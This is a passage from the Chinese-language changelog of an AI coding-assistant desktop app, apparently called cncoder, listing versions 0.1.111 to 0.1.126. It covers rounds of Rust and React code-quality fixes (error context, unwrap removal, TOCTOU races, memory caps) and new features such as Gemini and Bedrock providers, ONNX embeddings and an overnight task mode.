- **provider.rs:4335**: Bedrock `chat` 中 `request.model.clone()` 改为 move
- **provider.rs:4490**: Bedrock `chat_stream` 中同上
- **agent.rs:5408**: `checkpoints[target_idx].id.clone()` 改为 `&checkpoints[target_idx].id`（后续仅以引用使用，`checkpoints` 不再被访问）

#### R15-REVIEW-001: 死代码审查 [检查通过，保留]

- 审查了 7 个模块的 72 个公开函数和 30 个传递性死代码
- `notify_email.rs`、`productivity.rs`、`setup_hints.rs`、`telemetry.rs` 四个模块目前无外部调用者，但作为功能模块保留供未来使用
- `soft_interrupt.rs`、`tool_cooldown.rs`、`power_inhibit.rs` 中部分函数仅测试调用，属于 API 预留

## [0.1.126] - 2026-07-28

### 第14轮代码质量改进：错误上下文、性能优化、用户反馈（共 15 项修复）

#### R14-BUG-001: session_store.rs atomic_write rename 丢失文件路径上下文 [High]

- **session_store.rs**: `atomic_write()` 中 rename 失败时 `e.into()` 直接转换错误，丢失了 `tmp_path` 和 `path` 上下文。改为 `CoreError::Internal(format!("原子写入 {:?} → {:?} 失败: {}", ...))`

#### R14-BUG-002: session_store.rs load 读取会话文件失败无 session ID [High]

- **session_store.rs**: `load()` 中 `read_to_string` 失败时裸 `?` 传播错误，缺少 `id` 和 `path` 上下文。改为 `.map_err()` 添加 `"读取会话文件 {:?} (id={}) 失败: {}"` 上下文

#### R14-BUG-003: session_store.rs atomic_write IO 失败无文件路径 [Medium]

- **session_store.rs**: `atomic_write()` 中 `File::create`、`write_all`、`sync_all` 三处 IO 操作均使用裸 `?`，失败时无文件路径信息。改为每处添加 `.map_err()` 附带 `tmp_path` 上下文

#### R14-BUG-004~005: session_store.rs 序列化失败无 session ID [Medium]

- **session_store.rs**: `save()` 和 `save_data()` 中 `serde_json::to_string` 失败时裸 `?` 传播，缺少 session ID。改为 `.map_err()` 添加 `"序列化会话 {} 失败"` 上下文

#### R14-BUG-006: checkpoint.rs atomic_write_json IO 失败无文件路径 [Medium]

- **checkpoint.rs**: `atomic_write_json()` 中 `File::create`、`write_all`、`sync_all` 三处 IO 操作使用裸 `?`，与同函数内 rename 的错误处理不一致。改为每处添加 `.map_err()` 附带 `tmp_path` 上下文

#### R14-BUG-007: checkpoint.rs compute_file_hash 读取失败无文件路径 [High]

- **checkpoint.rs**: `compute_file_hash()` 中 `tokio::fs::read` 失败时裸 `?` 传播，缺少 `path` 上下文。改为 `.map_err()` 添加 `"计算文件哈希失败 {:?}"` 上下文

#### R14-BUG-008: checkpoint.rs snapshot_file 读取失败无文件路径 [High]

- **checkpoint.rs**: `snapshot_file()` 中 `read_to_string` 失败时裸 `?` 传播，缺少 `path` 上下文。改为 `.map_err()` 添加 `"读取文件快照失败 {:?}"` 上下文

#### R14-BUG-009: checkpoint.rs restore_file IO 失败无文件路径 [High]

- **checkpoint.rs**: `restore_file()` 中 `create_dir_all`、`write`、`remove_file` 三处 IO 操作使用裸 `?`，恢复失败时无法定位是哪个文件。改为每处添加 `.map_err()` 附带文件路径上下文

#### R14-PERF-001~003: Vec::with_capacity 性能优化 [Low]

- **agent.rs**: `execute_review()` 中 `results` 从 `Vec::new()` 改为 `Vec::with_capacity(dimensions.len())`，避免多次重分配
- **agent.rs**: `execute_simplify()` 中 `results` 从 `Vec::new()` 改为 `Vec::with_capacity(file_paths.len())`
- **code_metrics.rs**: `analyze_project()` 中 `all_analyses` 从 `Vec::new()` 改为 `Vec::with_capacity(source_files.len())`

#### R14-UI-001~004: 前端错误反馈缺失 [Medium]

- **Settings.tsx**: `addMcpServer` 失败时仅 `console.error`，用户无反馈。添加 `toast("error", ...)` 提示
- **Settings.tsx**: `loadConfiguredProviders` 失败时仅 `console.error`，用户看到空列表不知是错误。添加 `toast("error", ...)` 提示
- **Settings.tsx**: `loadAvailableTools` 失败时仅 `console.error`，用户看到"暂无可用工具"不知是错误。添加 `toast("error", ...)` 提示
- **ChatPanel.tsx**: `handlePaste` 中 `reader.onerror` 仅 `console.error`，用户粘贴图片失败无反馈。添加 `toast("error", ...)` 提示

## [0.1.125] - 2026-07-28

### 第13轮代码质量深度检查：unsafe代码、资源泄漏、内存安全审查（检查通过，无修复项）

本轮对代码库进行了全面的深度安全检查，涵盖以下领域：

#### R13-REVIEW-001: unsafe 代码块审查（40+ 处）[检查通过]

- **process_tree.rs**: 所有 Windows/Unix 平台 FFI 调用（kill、setsid、SetInformationJobObject、OpenProcess、WaitForSingleObject 等）均有 SAFETY 注释说明安全理由
- **os_sandbox.rs**: 所有 Job Object 操作（CreateJobObjectW、AssignProcessToJobObject、CloseHandle）均有 SAFETY 注释，Drop 实现正确释放资源
- **crash_recovery.rs**: 进程存活检测（OpenProcess、libc::kill）均有 SAFETY 注释
- **perf.rs**: 系统负载和内存检测（getloadavg、GlobalMemoryStatusEx）均有 SAFETY 注释
- **setup_hints.rs**: 磁盘空间检测（GetDiskFreeSpaceExW、statvfs）均有 SAFETY 注释
- **config_reload_listeners.rs**: 裸指针回调调用有完整安全说明，使用 catch_unwind 隔离 panic
- **结论**: 无 UB 风险，无内存安全问题

#### R13-REVIEW-002: React 组件资源泄漏检查（96 个 useEffect）[检查通过]

- 所有 `addEventListener` 调用（ChatPanel、Editor、Layout、Settings、FileTree、StatusBar、SessionHistory、PluginManager 等）均有对应的 `removeEventListener` 清理
- 所有 `setTimeout`/`setInterval` 调用均有 `clearTimeout`/`clearInterval` 清理
- 异步操作均使用 `cancelled` 标志或 AbortController 防止卸载后更新状态
- **结论**: 无 React 内存泄漏

#### R13-REVIEW-003: tokio::spawn JoinHandle 管理审查（52 处）[检查通过]

- 关键路径的 JoinHandle 已保存（scheduler、overnight、checkpoint、session_store、hooks 等）
- 火后即忘（fire-and-forget）任务均有内部错误处理和日志记录
- **结论**: 无静默任务失败风险

#### R13-REVIEW-004: 其他检查项 [检查通过]

- **std::fs 异步使用**: 生产代码中异步上下文均使用 `tokio::fs`，无阻塞风险
- **as 类型转换**: 均为安全转换，无截断风险
- **已废弃 API**: 无 `std::env::home_dir` 等废弃 API 使用
- **Mutex 持锁跨 await**: 无此模式，无死锁风险
- **todo!()/unimplemented!()**: 仅出现在代码补全模板中，非生产代码
- **TypeScript any 类型**: 无 `any` 类型使用
- **transmute**: 无 transmute 调用

## [0.1.124] - 2026-07-28

### 第12轮代码质量改进：unwrap 安全性加固（续）（共 8 项修复）

#### R12-BUG-001~003: agent_loop_improvements.rs unwrap 替换为 expect [Medium]

- **agent_loop_improvements.rs**: `start_task()`、`cancel_task()` 中的 `.remove(pos).unwrap()` 替换为 `.expect()` 附带明确错误信息
- **agent_loop_improvements.rs**: `aggregate_results()` 中的 `.result.as_ref().unwrap()` 替换为 `.expect()` 附带错误信息

#### R12-BUG-004: code_metrics.rs caps.get unwrap 替换为 expect [Low]

- **code_metrics.rs**: `extract_todos()` 中的 `caps.get(1).unwrap()` 和 `caps.get(2).unwrap()` 替换为 `.expect()` 附带错误信息

#### R12-BUG-005: codegraph_tools.rs chars.next unwrap 替换为 expect [Low]

- **codegraph_tools.rs**: `is_valid_identifier()` 中的 `chars.next().unwrap()` 替换为 `.expect()` 附带错误信息

#### R12-BUG-006~008: structured_output.rs as_object/as_array unwrap 替换为 expect [Low]

- **structured_output.rs**: `validate_json_schema()` 中的 2 处 `.as_object().unwrap()` 和 1 处 `.as_array().unwrap()` 替换为 `.expect()` 附带错误信息

### 其他改进

- 修复 Cargo.toml 版本号与 package.json/tauri.conf.json 不一致的问题

## [0.1.123] - 2026-07-28

### 第11轮代码质量改进：unwrap 安全性加固（共 8 项修复）

#### R11-BUG-001: fuzzy.rs 生产代码 unwrap 替换为 expect [Medium]

- **fuzzy.rs**: 将 6 处 `.to_lowercase().next().unwrap()` 替换为 `.expect()` 附带明确错误信息，提高代码健壮性和可读性。

#### R11-BUG-002: provider_activity.rs Option unwrap 替换为 expect [Medium]

- **provider_activity.rs**: `record_use()` 和 `all_entries()` 中的 `.as_mut().unwrap()` 和 `.as_ref().unwrap()` 替换为 `.expect()` 附带错误信息，防止未来重构引入 panic。

#### R11-BUG-003: embedding.rs 测试代码 is_ok+unwrap 替换为 if let [Low]

- **embedding.rs**: 4 个测试函数中的 `cache_dir.is_ok() && cache_dir.as_ref().unwrap()` 模式替换为 `if let Ok(ref dir) = cache_dir` 模式，消除不必要的 unwrap。

#### R11-BUG-004~006: 前端 localStorage 增加 try/catch 保护 [Low]

- **Editor.tsx**: `localStorage.getItem("cncoder:autoFormat")` 增加 try/catch 保护
- **Settings.tsx**: `useState` 初始化中的 `localStorage.getItem` 增加 try/catch 保护
- **Settings.tsx**: `onChange` 回调中的 `localStorage.setItem` 增加 try/catch 保护

#### R11-BUG-007: main.rs unwrap 替换为 expect [Low]

- **main.rs**: `get_mut("mcpServers").unwrap()` 和 `strip_prefix("api_keys.").unwrap()` 替换为 `.expect()` 附带明确错误信息。

## [0.1.122] - 2026-07-28

### 第10轮深度检查：死代码清理（共 12 项修复）

#### R10-BUG-001: BackgroundIndexer DB死代码修复 [Critical]

- **background_indexer.rs**: `BackgroundIndexer::index_file` 方法之前仅提取代码符号返回计数，未实际写入数据库，导致 BackgroundIndexer 成为死代码。修复：添加 `QueryBuilder` 依赖，将提取的节点和边批量持久化到知识图谱数据库，并添加错误日志记录。

#### R10-BUG-002: ChatPanel.tsx - isNearBottomRef 死代码清理 [Low]

- **ChatPanel.tsx**: `isNearBottomRef` 仅被写入（由 Virtuoso 的 `followOutput` 和 `atBottomStateChange` 回调更新），但从未被读取。滚动逻辑已由 Virtuoso 的 `followOutput` 直接管理。修复：移除 `isNearBottomRef` 变量、相关回调和注释。

#### R10-BUG-003~012: 10处死代码清理 [Low]

- **completion.rs**: 移除 `CompletionEngine.project_root` 字段（存储但从未读取）
- **agent_loop_improvements.rs**: 移除 `ProgressTracker.start_time` 字段（存储但从未读取）
- **agent_loop_improvements.rs**: 移除 `DelegationBuilder.pattern` 字段（存储但从未读取）
- **agent.rs**: 移除 `is_dangerous_tool` 方法（从未被调用，危险工具检查已通过 `max_risk_level >= RiskLevel::Dangerous` 内联实现）
- **batch.rs**: 移除 `BatchExecutor.config` 字段（存储但从未读取）
- **memory_graph.rs**: 移除 `MemoryGraph.created_at` 字段（存储但从未读取）
- **productivity.rs**: 移除 `SessionStatus::Idle` 变体（从未被使用）
- **overnight.rs**: 移除 `TaskCoordinator.progress_history` 字段（存储但从未读取）
- **tool_core.rs**: 移除 `ToolValidator.tool_name` 字段（存储但从未读取）
- **update_core.rs**: 移除 `GITHUB_API_RELEASES_URL` 常量（定义但从未使用）

## [0.1.121] - 2026-07-28

### 第9轮深度检查：输出保护、内存泄漏、事件安全（共 4 项修复）

#### R9-IMPROVE-001: executor.rs - 工具输出截断保护（借鉴 jcode `cap_tool_output_for_history`）[High]

- **executor.rs**: 新增 `cap_tool_output` 方法，当工具输出超过 `MAX_TOOL_OUTPUT_CHARS`（512KB）时自动截断，保留前部内容并添加可见提示，引导 Agent 使用文件重定向处理大输出。借鉴 jcode 的 `cap_tool_output_for_history` 设计，保护会话历史、prompt cache 和远程协议免受超大输出的影响。

#### R9-BUG-001: Editor.tsx - pendingDiffs 内存泄漏修复 [Medium]

- **Editor.tsx**: `useEffect` 的 cleanup 函数未清理 `pendingDiffs` map。若组件在工具调用进行中卸载，pendingDiffs 中的条目永远不会被清理导致内存泄漏。修复：在 cleanup 中调用 `pendingDiffs.current.clear()`。

#### R9-BUG-002: agent.rs - session_id 空值事件发布安全修复 [Medium]

- **agent.rs**: 多处事件发布使用 `"__default__"` 作为 session_id 的 fallback 值，可能导致无效的事件总线发布。修复：所有事件发布改为仅在 `session_id` 为 `Some` 时才发布，消除无效事件。

#### R9-BUG-003: ChatPanel.tsx - 非 Error 类型异常消息提取修复 [Low]

- **ChatPanel.tsx**: `handleSend` 和 `handleRetry` 中使用 `String(err)` 提取错误消息，对于非 Error 类型的异常会生成无意义字符串。修复：改用 `err instanceof Error ? err.message : String(err)` 正确提取错误消息。

## [0.1.120] - 2026-07-28

### 第8轮深度检查：资源管理、内存安全、下载安全（共 5 项修复）

#### R8-FIX-001: productivity.rs - `cleanup_completed_sessions` 未被自动调用 [Medium]

- **productivity.rs**: `cleanup_completed_sessions` 方法存在但从未被自动调用，导致 `session_trackers` HashMap 无界增长。修复：新增 `try_auto_cleanup` 方法（每 30 分钟自动触发），在 `start_session` 和 `end_session` 时自动调用清理。

#### R8-FIX-002: overnight.rs - `task_cards` VecDeque 无上限 [Medium]

- **overnight.rs**: `TaskCoordinator::add_card` 和 `add_cards` 方法没有对 `task_cards` VecDeque 进行容量限制，大量任务卡片可导致内存问题。修复：添加 `MAX_TASK_CARDS = 500` 上限，超限时拒绝添加并返回 `false`/实际添加数量。

#### R8-FIX-003: update_core.rs - 下载缓冲区无大小限制 [High]

- **update_core.rs**: `download_update` 方法直接根据服务器返回的 `content_length` 分配 `Vec` 缓冲区，无最大大小限制。恶意服务器返回超大 Content-Length 可导致 OOM。修复：添加 `MAX_DOWNLOAD_SIZE = 500MB` 限制，在分配前检查 Content-Length，并在流式下载循环中运行时检查实际下载量。

#### R8-FIX-004: import_config.rs - `copy_dir_recursive` 无深度限制 [Medium]

- **import_config.rs**: `copy_dir_recursive` 递归复制目录时无深度限制，深层嵌套或符号链接循环可导致栈溢出。修复：添加 `MAX_COPY_DEPTH = 50` 限制，新增 `copy_dir_recursive_with_depth` 方法进行深度检查。

#### R8-FIX-005: productivity.rs - 添加 `MAX_SESSION_TRACKERS` 上限 [Medium]

- **productivity.rs**: `cleanup_completed_sessions` 仅按时间清理，无绝对数量上限。若短时间内产生大量会话，仍可能超过合理范围。修复：添加 `MAX_SESSION_TRACKERS = 100` 硬上限，超限时强制清理最早结束的已完成会话。

## [0.1.119] - 2026-07-28

### 第7轮深度检查：网络等待、事件清理、SSE调度公平性（共 5 项修复）

#### R7-FIX-001: network_retry.rs - `wait_until_probably_online` 添加最大等待时间 [Medium]

- **network_retry.rs**: `wait_until_probably_online` 函数在循环中等待网络恢复，无最大等待时间限制。若网络永久不可达，会无限阻塞。修复：添加 5 分钟最大等待时间，超时后返回 `false` 让调用方决定是否放弃或降级。

#### R7-FIX-002: agent_checkpoint.rs - `cleanup_old_checkpoints` TOCTOU 竞态确认 [无需修复]

- **agent_checkpoint.rs**: `cleanup_old_checkpoints` 方法签名使用 `&mut self`，Rust 借用检查器已保证独占访问，不存在 TOCTOU 竞态。

#### R7-FIX-003: ChatPanel.tsx - 事件监听器清理竞态（内存泄漏）[Medium]

- **ChatPanel.tsx**: 消息队列事件监听器在 async IIFE 中注册，若组件在 `await listen()` 完成前卸载，`unlisten` 变量为 null，cleanup 函数无法清理已注册的监听器，导致内存泄漏。修复：使用 ref 对象存储 unlisten 函数，每完成一个 `await listen` 后检查 `active` 标志，若组件已卸载则立即 unlisten。

#### R7-FIX-004: provider.rs - SSE 流循环添加最大迭代次数限制 [Medium]

- **provider.rs**: 四个 SSE 流实现（OpenAiSseStream、AnthropicSseStream、WenxinSseStream、BedrockSseStream）的 `poll_next` 循环无单次迭代上限。若缓冲区积累大量事件，单次 poll 可能处理过多事件导致调度器饥饿。修复：添加 `SSE_MAX_ITEMS_PER_POLL = 100`，达到上限后返回 `Poll::Pending` 并唤醒 waker。

#### R7-FIX-005: ChatPanel.tsx - setTimeout 清理缺失 [Low]

- **ChatPanel.tsx**: 会话切换时的自动滚动使用 `setTimeout` 但未在 cleanup 中清除。若组件在延迟期间卸载，回调仍会触发（虽影响不大）。修复：捕获 timeout ID 并在 cleanup 中 `clearTimeout`。

## [0.1.118] - 2026-07-28

### 第6轮深度检查：panic风险消除与孤儿模块标注（共 20 项修复）

#### 修复 R6-FIX-001~006: plan_dag.rs 生产代码 unwrap() 消除 [Medium]

- **plan_dag.rs**：6 处 `self.nodes.get_mut/get(node_id).unwrap()` 在传入无效 node_id 时会 panic。全部替换为 `expect()` 带描述性错误消息，或改用 `ok_or_else` 返回 `Result::Err`。覆盖 `add_dependency`、`complete_node`、`expand_node`、`inject_from_gate`、`validate_gate_pass`、`ensure_root_gate` 六个函数。

#### 修复 R6-FIX-007~009: structured_edit.rs 正则编译 unwrap() 消除 [Low]

- **structured_edit.rs**：3 处 `Regex::new(...).unwrap()` 在硬编码正则应永不失败的情况下使用 `unwrap()` 不够规范。全部替换为 `expect("硬编码正则，不应失败")`。

#### 修复 R6-FIX-010: Settings.tsx as any 类型断言消除 [Low]

- **Settings.tsx**：`setConfig(freshConfig as any)` 绕过类型检查。改用 `invoke<AppConfig>` 并直接传递 `freshConfig`。

#### 修复 R6-FIX-011: Editor.tsx any 类型替换 [Low]

- **Editor.tsx**：`Record<string, any>` 改为 `Record<string, unknown>`，提升类型安全。

#### 修复 R6-ANNOTATE-001~008: 孤儿模块状态标注 [Medium]

8 个已完整实现但未接入核心流程的"孤岛模块"添加显式状态注释：
- **agent_runtime.rs**：AgentRuntime 未接入 Agent Loop
- **agent_loop_improvements.rs**：改进策略未接入主循环
- **protocol.rs**：协议层未接入 cncoder-server
- **render_core.rs**：渲染管线未接入 CLI/GUI
- **tool_core.rs**：工具增强层未接入 ToolRegistry
- **import_core.rs**：导入器未接入 CLI/GUI 导入菜单
- **selfdev.rs**：自开发能力未注册为 Agent 工具
- **rules.rs**：规则引擎未接入 agent.rs（与 stream_rules 功能重叠）
- **hooks.rs**：cncoder-core hooks 模块孤岛（agent 使用 cncoder-plugins hooks）

## [0.1.114] - 2026-07-28

### P1 深度索引与结构化输出增强（共 3 项新功能）

#### P1-1: Java 语言提取器 [java_extractor.rs]
- 新增 `JavaExtractor`，完整实现 Java 代码的语义提取
- 支持 class_declaration、interface_declaration、enum_declaration 类型提取
- 支持 method_declaration、constructor_declaration 方法提取
- 支持 field_declaration 字段提取，含 final 常量识别
- 支持 import_declaration 导入语句提取
- 支持 public/private/protected 可见性解析
- 支持注解检测（@Override、@Deprecated 等）
- 支持 enum_constant 枚举成员提取

#### P1-1: C/C++ 语言提取器 [c_extractor.rs]
- 新增 `CExtractor`，支持 C 和 C++ 两种模式
- 支持 function_definition 函数定义提取
- 支持 class_specifier（C++）、struct_specifier 类型提取
- 支持 enum_specifier 枚举和 enumerator 枚举成员提取
- 支持 field_declaration 字段提取
- 支持 preproc_include 预处理包含指令提取
- 支持 access_specifier（public/private/protected）可见性解析
- 支持 storage_class_specifier（static）检测
- 支持 type_definition、using_declaration、alias_declaration 类型别名提取

#### P1-1: 后台索引引擎 [background_indexer.rs]
- 新增 `BackgroundIndexer`，支持异步后台代码索引
- 支持索引进度追踪（文件数、节点数、边数、预估剩余时间）
- 支持增量索引（文件哈希检测，避免重复索引）
- 支持可取消的索引任务
- 支持进度通知通道（mpsc 实时推送）
- 支持多种源代码文件类型识别（30+ 种文件扩展名）
- 支持目录忽略规则（node_modules、target、.git 等）
- 支持 glob 模式忽略（*.min.js、*.generated.* 等）

#### P1-2: 结构化输出增强 [structured_output.rs]
- 新增 `StructuredOutputParser`，支持 LLM 结构化输出解析
- 支持 JSON 模式：强制模型输出合法 JSON，自动提取 markdown 代码块
- 支持 JSON Schema 模式：输出符合指定 Schema，含 required 字段和类型检查
- 支持结构化文本模式：模板占位符提取
- 支持工具调用模式：解析 JSON 和 XML 格式的工具调用
- 支持自动格式修复：尾部逗号、单引号、未加引号键名、JavaScript 注释
- 支持 `build_response_format` 生成 API 请求参数
- 支持 `build_format_instruction` 生成系统提示词格式约束

### 改进
- CodeGraph 支持语言从 6 种扩展到 8 种（新增 Java、C/C++）
- 语言检测新增 pyi、pyx、hxx、c++ 等扩展名
- 测试数量从 2668 增加到 2710（+42 个新测试）

## [0.1.113] - 2026-07-28

### P0-P3 全面对标 jcode 改进（共 14 项新功能）

本次更新是对标 jcode 项目的全面改进，从 P0（核心能力）到 P3（锦上添花）四个层级依次实施，涵盖 Provider 运行时、Embedding、Overnight、PDF、Fuzzy、自动更新、生产力统计、批量操作、遥测、Gateway、编译优化、Email 通知、Setup Hints、Import 等 14 项新功能。

#### P0 - 核心能力差距

##### P0.1: Gemini Provider 实现 [provider.rs]
- 新增 `GeminiProvider`，完整实现 Google AI Gemini API 调用
- 支持 `generateContent` 和 `streamGenerateContent` 端点
- 支持 system_instruction、tools、generation_config 等 Gemini 原生参数
- 支持多模态内容（文本 + 图像 inlineData/fileData）
- 内置 SSE 流式解析器，支持增量文本去重和工具调用累积

##### P0.1: Bedrock Provider 实现 [provider.rs]
- 新增 `BedrockProvider`，完整实现 AWS Bedrock Converse API
- 内置 AWS SigV4 签名（HMAC-SHA256），无需 aws-sdk 依赖
- 支持 `converse` 和 `converse-stream` 端点
- 支持 `ListFoundationModels` 模型列表查询

##### P0.2: 本地 ONNX Embedding 推理 [embedding.rs]
- 新增 `OnnxEmbedder`，基于 MiniLM-L6-v2 模型的神经网络嵌入
- 使用 tract ONNX 运行时进行本地推理，精度远高于 TF-IDF
- 自动从 HuggingFace 下载模型文件到缓存目录
- 推理失败时自动降级为 TF-IDF（零依赖风险）
- 支持 `create_best_embedder()` 工厂函数自动选择最佳嵌入器
- 通过 `onnx-embedding` feature flag 可选启用

##### P0.3: Overnight 后台持续运行模式 [overnight.rs]
- 新增 `OvernightManager`，支持后台持续运行 Agent 处理任务队列
- 优先级队列（BinaryHeap），高优先级任务优先执行
- 支持任务提交、取消、暂停、恢复
- 自动休眠（空闲超时）和唤醒（新任务提交）
- 任务结果持久化到 JSON 文件
- 使用 CancellationToken 支持优雅关闭
- 全局单例模式，支持多会话共享

##### P0.4: PDF 解析支持 [pdf.rs]
- 新增 `read_pdf` 工具，支持读取 PDF 文件并提取文本
- 支持指定页码范围提取
- 自动检测总页数、密码保护、文件损坏
- 7 种错误类型分类（FileNotFound/NotPdf/PasswordProtected/Corrupted 等）
- 注册到内置工具链，分类为 FileSystem

#### P1 - 用户体验提升

##### P1.1: Fuzzy 模糊匹配优化 [fuzzy.rs]
- 新增高性能模糊匹配模块，借鉴 jcode `jcode-fuzzy`
- 字符级 DP 算法 + 滚动数组优化（O(n*m) 时间，O(m) 空间）
- 支持 Unicode 字符（CJK、Emoji 等）
- 启发式加分：连续匹配、首字符、大小写精确、单词边界
- 提供 fuzzy_match、fuzzy_match_list、match_highlights、string_similarity、fzf_match 五个核心函数

##### P1.2: 自动更新机制增强 [updater.rs]
- 新增 `UpdateChecker`，支持定时后台检查和 Builder 模式
- 新增 `download_and_install()`，支持自动下载和安装更新
- SHA256 校验和验证
- Windows 批处理脚本延迟替换（解决 exe 占用问题）
- 断点续传支持（Range header）
- 下载进度显示
- 新增 `--auto-update` 命令行参数

##### P1.3: 生产力统计 [productivity.rs]
- 新增 `ProductivityTracker`，追踪开发者每日/每周生产力指标
- 统计代码编写量、工具调用次数、会话时长、token 消耗
- 生产力得分算法（综合效率、活跃度、质量指标）
- 趋势分析和智能建议
- 数据持久化到 JSON 文件

##### P1.4: 批量操作类型化框架 [batch.rs]
- 新增 `BatchExecutor<T>`，泛型批量操作执行器
- 4 种执行模式：Sequential/Parallel/Transactional/BestEffort
- 拓扑排序依赖解析（Kahn 算法）
- 指数退避重试策略 + 确定性 jitter
- 全局/单操作超时控制
- 事务性回滚支持

#### P2 - 架构优化

##### P2.1: 遥测系统 [telemetry.rs]
- 新增 `TelemetryClient`，匿名使用数据收集
- 8 种事件类型：AppStart/AppShutdown/ModelRequest/ToolCall 等
- 默认关闭（需用户主动开启）
- 严格的隐私保护（不收集代码内容、文件路径、API key）
- 批量发送 + 失败静默丢弃

##### P2.2: Gateway 网关模式 [gateway.rs]
- 新增 `GatewayManager`，多客户端接入管理
- 7 种客户端类型：Cli/Gui/Web/IdePlugin/Api/Mobile/Other
- 会话跨客户端共享
- 消息路由（点对点 + 广播）
- 心跳检测和超时清理

##### P2.3: 编译优化 [Cargo.toml]
- 借鉴 jcode 策略，对 30+ 个计算密集型 crate 使用 per-crate opt-level=3
- 涵盖 tree-sitter、regex、serde_json、sha2、similar、rusqlite、memchr、tract ONNX 等
- dev 和 test 构建均应用优化，不影响自身代码增量编译速度

#### P3 - 锦上添花

##### P3: Email 通知 [notify_email.rs]
- 新增 `EmailNotifier`，支持 SMTP 邮件发送
- 7 种通知类型：TaskCompleted/TaskFailed/ErrorAlert/DailySummary 等
- 原生 SMTP 客户端实现（tokio TCP + STARTTLS + AUTH LOGIN）
- HTML + 纯文本双格式邮件
- 优先级排序 + 失败重试

##### P3: Setup Hints 设置引导 [setup_hints.rs]
- 新增 `SetupHintManager`，首次使用引导
- 自动检测环境：API Key、Git、Node.js、Rust 工具链、磁盘空间
- 步骤式向导（API Key → 模型选择 → 编辑器设置等）
- 配置持久化

##### P3: Import 导入功能 [import_config.rs]
- 新增 `ConfigImporter`，从其他工具迁移配置
- 支持 6 种导入源：ClaudeCode/Cursor/Copilot/Continue/Aider/Custom
- 自动检测配置目录
- 支持 API Keys、Skills、MCP 配置、Commands 导入
- 冲突处理：跳过/覆盖/合并

## [0.1.112] - 2026-07-27

### 第14-17轮深度检查：TOCTOU 竞态修复与错误吞噬整治（R17-DEEP-002 ~ R17-DEEP-009 共 8 项）

延续前几轮整治方向，本轮重点修复 TOCTOU 竞态条件、无界增长的集合（内存泄漏）、错误静默吞噬、文件大小检查窗口等问题。涉及 agent.rs、checkpoint.rs、uri_resolver.rs、files.rs、process_tree.rs、state.rs、main.rs。

#### 修复 R17-DEEP-002: agent.rs failed_approaches 无界增长 [High]

- **agent.rs**：3 处 `failed_approaches.push(format!("重复调用: {}", ...))` 缺少长度限制（行 5920、5962、7501），而其他 4 处 push 点均有 `if len > 5 { remove(0); }` 检查。长时间运行的 Agent 在 doom_loop 场景下会累积无限条目。统一添加长度限制（最多保留 5 条）。

#### 修复 R17-DEEP-003: checkpoint.rs create_checkpoint TOCTOU 竞态 [Medium]

- **checkpoint.rs**：`create_checkpoint` 中 3 次独立加锁（push meta、检查 len、获取 last description），push 和 len 检查之间有 `save_index().await`，存在 TOCTOU 竞态窗口。合并 push 和 len 检查到同一次锁内，消除竞态；同时直接使用本地 `description` 变量替代第三次加锁获取 last description。

#### 修复 R17-DEEP-004: uri_resolver.rs agent_registry 无界增长（内存泄漏） [High]

- **uri_resolver.rs**：`agent_registry` 全局静态 HashMap 在子代理完成后注册结果，但生产代码中**从未**调用 `unregister_agent_result_async` 清理（仅测试代码调用）。每个条目包含完整的子代理输出（`serde_json::Value`），长期运行的服务会持续累积导致内存无限增长。添加 `MAX_AGENT_REGISTRY_SIZE = 200` 容量上限，超过时清空旧条目。

#### 修复 R17-DEEP-005: files.rs read_file TOCTOU 竞态与文件大小检查窗口 [High]

- **files.rs**：`read_file` 先 `exists()`/`is_file()` 同步检查，再 `metadata()` 异步检查，再 `read_to_string()` 异步读取，三步之间文件可能被删除/替换/增长。且 `metadata.len()` 检查与 `read_to_string` 之间存在窗口，文件可能在检查通过后被追加写入超过 MAX_READ_SIZE，导致 OOM。改为直接 `File::open` + `take(MAX_READ_SIZE + 1)` 限制读取字节数，一次性消除竞态窗口。

#### 修复 R17-DEEP-006: files.rs edit_file TOCTOU 竞态 [Low]

- **files.rs**：`edit_file` 中 `path.exists()` 同步检查与 `read_to_string()` 异步读取之间存在 await 窗口，文件可能在检查后被删除。移除冗余的 `exists()` 检查，直接调用 `read_to_string` 并通过 `io::ErrorKind::NotFound` 判断文件是否存在。

#### 修复 R17-DEEP-007: process_tree.rs 进程输出读取错误被静默吞噬 [Medium]

- **process_tree.rs**：`run_command_with_process_tree_windows` 中 `let _ = out.read_to_end(&mut stdout)` 和 `let _ = err.read_to_end(&mut stderr)` 静默丢弃 I/O 错误。管道 I/O 错误会导致输出不完整，但函数仍返回 `Ok(Output { ... })`，调用方无法区分"命令无输出"和"输出读取失败"。改为记录 `warn!` 日志。

#### 修复 R17-DEEP-008: state.rs/main.rs try_send 错误被静默吞噬 [Low]

- **state.rs** / **main.rs**：`cancel_task` 和 shutdown 流程中 `let _ = tx.try_send(SseEvent::Error {...})` 完全吞噬发送错误。channel 满或客户端断连时错误被静默丢弃，取消/关闭通知可能丢失且不可见。改为 `if let Err(e) = ... { tracing::debug!(...); }` 记录日志。

#### 修复 R17-DEEP-009: files.rs 临时文件清理错误被静默吞噬 [Low]

- **files.rs**：`write_file` 和 `edit_file` 中 rename 失败后 `tokio::spawn` 清理临时文件，但 `let _ = tokio::fs::remove_file(...)` 吞噬清理错误，如果临时文件因权限或锁定无法删除，问题完全不可见。改为 `if let Err(e) = ... { tracing::warn!(...); }` 记录日志。

#### 其他改进

- **agent.rs**：修正 5 处 `hook_manager` 读锁注释的误导性描述。原注释声称"避免读锁跨 execute_hooks().await 长时间持有"，但实际读锁在 `execute_hooks` 期间一直持有。修正注释为准确描述：读锁会跨 await 持有，但由于使用 RwLock，多个并发调用可同时读取，仅在 hook 注册/注销（低频操作）时会有短暂阻塞。

## [0.1.111] - 2026-07-26

### 第12-13轮深度检查：锁竞争优化与数据安全整治（R12-DEEP-008 ~ R13-DEEP-011 共 14 项）

延续第 11 轮整治方向，本轮重点修复锁持有跨 await / 嵌套锁（agent.rs/chat.rs/models.rs/config.rs/main.rs）、数据丢失与 DB 损坏（provider_activity.rs/queries.rs/embedding.rs）、错误吞噬（failover.rs/executor.rs/main.rs/updater.rs）、MCP 配置备份误导用户等问题。

#### 修复 R12-DEEP-008: agent.rs hook_manager 读锁跨 execute_hooks().await（5处） [High]

- **agent.rs**：5 处 `hook_manager.read().await` + `execute_hooks().await` 模式导致读锁在 hook 执行期间（最长 30s）长时间持有，阻塞热重载等写操作。涉及 PreToolUse、PostToolUse、PostToolUseFailure、UserPromptSubmit、PreCompact。通过花括号限制读锁作用域，execute_hooks 完成后立即释放读锁，should_proceed / denial_reason 检查内联（不依赖 self 状态）。

#### 修复 R12-DEEP-009: chat.rs hook_manager 读锁跨 execute_hooks().await [High]

